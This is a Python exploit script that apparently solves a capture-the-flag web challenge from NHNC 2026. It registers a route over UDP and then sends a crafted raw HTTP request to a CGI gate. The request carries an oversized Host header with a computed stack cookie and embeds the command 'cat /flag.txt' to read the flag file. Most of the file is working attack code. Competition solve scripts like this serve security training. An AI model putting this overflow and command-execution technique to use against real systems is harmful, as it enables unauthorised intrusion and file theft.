#!/usr/bin/env python3
import argparse
import html
import json
import random
import re
import socket
import time
import urllib.parse
import urllib.request
import http.cookiejar
from pathlib import Path

import craft_full_gate_body as craft
import sys

# NOTE (curated for writeup/submission — see solve_remote.py in this folder): the original live
# capture imported the UDP route-registration helper from a sibling attempt-codex-01/ directory
# that was not preserved in the archived tree. This curated copy imports the local stub instead;
# `register_route()` below will raise NotImplementedError until that primitive is re-implemented
# (see solve_remote.py's docstring + writeup/archive/writeup.md "Layer 1"). The courier.cgi gate
# reconstruction (build_request() below, and craft_full_gate_body.py) is unaffected and fully
# reproducible on its own (see worker_http_gate_probe.py-style local proof in the archive writeup).
ATT = Path(__file__).resolve().parent
sys.path.insert(0, str(ATT))
import solve_remote


OUT = ATT / "remote_http_gate"


def post_create(instancer: str, token: str, out_dir: Path) -> str:
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data = urllib.parse.urlencode({"token": token, "captcha": ""}).encode()
    req = urllib.request.Request(
        instancer.rstrip("/") + "/create",
        data=data,
        method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-iloveproxy-http-gate03"},
    )
    with opener.open(req, timeout=15) as r:
        body = r.read().decode(errors="replace")
    (out_dir / "create_response_redacted.html").write_text(body.replace(token, "[REDACTED]"), encoding="utf-8")
    urls = re.findall(r"https?://[A-Za-z0-9_.:-]+", html.unescape(body))
    urls = [u for u in urls if "github.com" not in u and "160.30.99.189:8100" not in u]
    if not urls:
        raise RuntimeError("no instance URL found")
    return urls[0]


def recv_all(sock):
    chunks = []
    while True:
        data = sock.recv(65536)
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)


def raw_http(host, port, request: bytes, timeout=10):
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(request)
        s.shutdown(socket.SHUT_WR)
        return recv_all(s)


def make_head(lines):
    return ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")


def head_lines(host, content_length, stage):
    lines = [
        "POST /YcGmCHk-vy HTTP/1.1",
        f"Host: {host}",
        "User-Agent: codex-http-gate03",
        "Connection: close",
        f"Content-Length: {content_length}",
        f"CGI_STACK_STAGE: {stage}",
        "-tveemh: LSYMm.",
    ]
    lines.extend(["l: x"] * 30)
    return lines


def build_request(iterations=4):
    h0c, h10 = 0x11, 29
    content_length = 0x240
    seed = craft.mix64((h0c << 44) ^ (h10 << 19) ^ 0x484570243E202F2C)
    host_cookie = ((content_length << 7) ^ seed ^ 0x5353495F504F5354) & 0xFFFFFFFFFFFF
    host = ("A" * 0x558) + f"{host_cookie:012x}:7000"
    stage = "0" * 16
    head = None
    body = None
    summary = None
    for _ in range(iterations):
        head = make_head(head_lines(host, content_length, stage))
        body, env, summary = craft.build(b"cat /flag.txt", content_length, path_info=b"/YcGmCHk-vy", courier_head=head)
        stage = env["CGI_STACK_STAGE"]
    request = head + body
    return request, {
        "path": "/YcGmCHk-vy",
        "host_header": host,
        "stage_header": re.search(br"CGI_STACK_STAGE: ([0-9a-f]{16})", head).group(1).decode(),
        "next_stage": stage,
        **summary,
        "request_len": len(request),
    }


def register_route(base: str, path="/YcGmCHk-vy", target="courier:7000"):
    u = urllib.parse.urlparse(base)
    host = u.hostname
    port = u.port or (443 if u.scheme == "https" else 80)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    seed = random.randrange(1, 0xFFFFFFFF)
    gkey = solve_remote.send_seed(sock, host, port, seed)
    time.sleep(0.15)
    solve_remote.send_route(sock, host, port, gkey, path, target)
    time.sleep(0.35)
    sock.close()
    return host, port


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--instancer", default="http://160.30.99.189:8100/")
    ap.add_argument("--token-file", default="/Users/jeromequeck/CTF/competitions/nhnc-2026/.token")
    ap.add_argument("--base", default="")
    ap.add_argument("--out-dir", default=str(OUT))
    ap.add_argument("--iterations", type=int, default=4)
    args = ap.parse_args()
    out_dir = Path(args.out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)

    if args.base:
        base = args.base
    else:
        token = Path(args.token_file).read_text(encoding="utf-8").strip()
        base = post_create(args.instancer, token, out_dir)

    request, meta = build_request(args.iterations)
    (out_dir / "request.bin").write_bytes(request)
    (out_dir / "request_meta.json").write_text(json.dumps(meta, indent=2) + "\n")

    host, port = register_route(base)
    resp = raw_http(host, port, request)
    text = resp.decode("latin1", "replace")
    (out_dir / "response.raw").write_bytes(resp)
    flag_match = re.search(r"NHNC\{[^\r\n}]+\}", text)
    result = {
        "instance": base,
        "host": host,
        "port": port,
        "flag": flag_match.group(0) if flag_match else "",
        "status": text.splitlines()[0] if text else "",
        "body_prefix": text.split("\r\n\r\n", 1)[-1][:500],
        "meta": meta,
    }
    (out_dir / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    print(json.dumps(result, indent=2))
    return 0 if result["flag"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
